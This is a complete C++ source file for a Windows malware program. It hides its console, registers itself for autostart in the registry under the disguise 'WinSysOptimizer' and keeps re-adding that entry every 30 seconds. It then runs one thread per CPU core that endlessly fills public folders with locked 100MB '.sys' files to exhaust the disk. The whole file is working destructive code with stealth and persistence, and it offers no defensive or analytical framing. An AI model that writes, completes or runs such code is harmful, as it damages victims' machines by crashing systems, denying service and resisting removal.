#include <windows.h>
#include <iostream>
#include <fstream>
#include <string>
#include <vector>
#include <thread>
#include <filesystem> // Replaces direct.h for modern path handling


using namespace std;
namespace fs = std::filesystem;


// Hide Console Window
void Hide() {
    HWND hWnd = GetConsoleWindow();
    if (hWnd) ShowWindow(hWnd, SW_HIDE);
}


// Registry Auto-Repair using RegCreateKeyEx
void EnsurePersistence() {
    char srPath[MAX_PATH];
    if (GetModuleFileNameA(NULL, srPath, MAX_PATH) == 0) return;


    HKEY hKey;
    // RegCreateKeyEx ensures the key exists or opens it if it does
    if (RegCreateKeyExA(HKEY_CURRENT_USER, 
        "Software\\Microsoft\\Windows\\CurrentVersion\\Run", 
        0, NULL, REG_OPTION_NON_VOLATILE, KEY_SET_VALUE, NULL, &hKey, NULL) == ERROR_SUCCESS) {
        
        RegSetValueExA(hKey, "WinSysOptimizer", 0, REG_SZ, (const BYTE*)srPath, (DWORD)strlen(srPath) + 1);
        RegCloseKey(hKey);
    }
}


// Disk Exhaustion Loop
void ExhaustDisk(int threadID) {
    string folderPath = "C:\\Users\\Public\\SysCache_" + to_string(threadID) + "\\";
    
    try {
        // Recursive directory creation
        fs::create_directories(folderPath);
    } catch (...) { return; }


    // 1MB Data Buffer
    vector<char> buffer(1024 * 1024, 'X');
    int fileCount = 0;


    while (true) {
        fileCount++;
        string path = folderPath + to_string(fileCount) + ".sys";


        // Create with 0 share mode for exclusive lock
        HANDLE hFile = CreateFileA(path.c_str(), GENERIC_WRITE, 0, NULL, 
                                   CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        
        if (hFile != INVALID_HANDLE_VALUE) {
            DWORD written;
            // Write 100MB per file
            for (int i = 0; i < 100; i++) {
                if (!WriteFile(hFile, buffer.data(), (DWORD)buffer.size(), &written, NULL)) break;
            }
            // Keep hFile open to maintain the lock; do not CloseHandle(hFile)
        }
        Sleep(50); // Balanced I/O delay to prevent system-wide kernel hang
    }
}


int main() {
    // Single instance check
    HANDLE hMutex = CreateMutexA(NULL, FALSE, "Global\\8east2026_UniqueMutex");
    if (hMutex == NULL || GetLastError() == ERROR_ALREADY_EXISTS) return 0;


    Hide();
    EnsurePersistence();


    // Fallback for hardware_concurrency (returns 0 if unknown)
    unsigned int cores = thread::hardware_concurrency();
    if (cores == 0) cores = 1;


    vector<thread> workers;
    for (unsigned int i = 0; i < cores; i++) {
        workers.push_back(thread(ExhaustDisk, (int)i));
    }


    // Maintenance loop
    while (true) {
        EnsurePersistence();
        Sleep(30000); // Re-check every 30 seconds
    }


    // Clean up (though loop is infinite)
    for (auto& th : workers) {
        if (th.joinable()) th.join();
    }
    
    return 0;
}
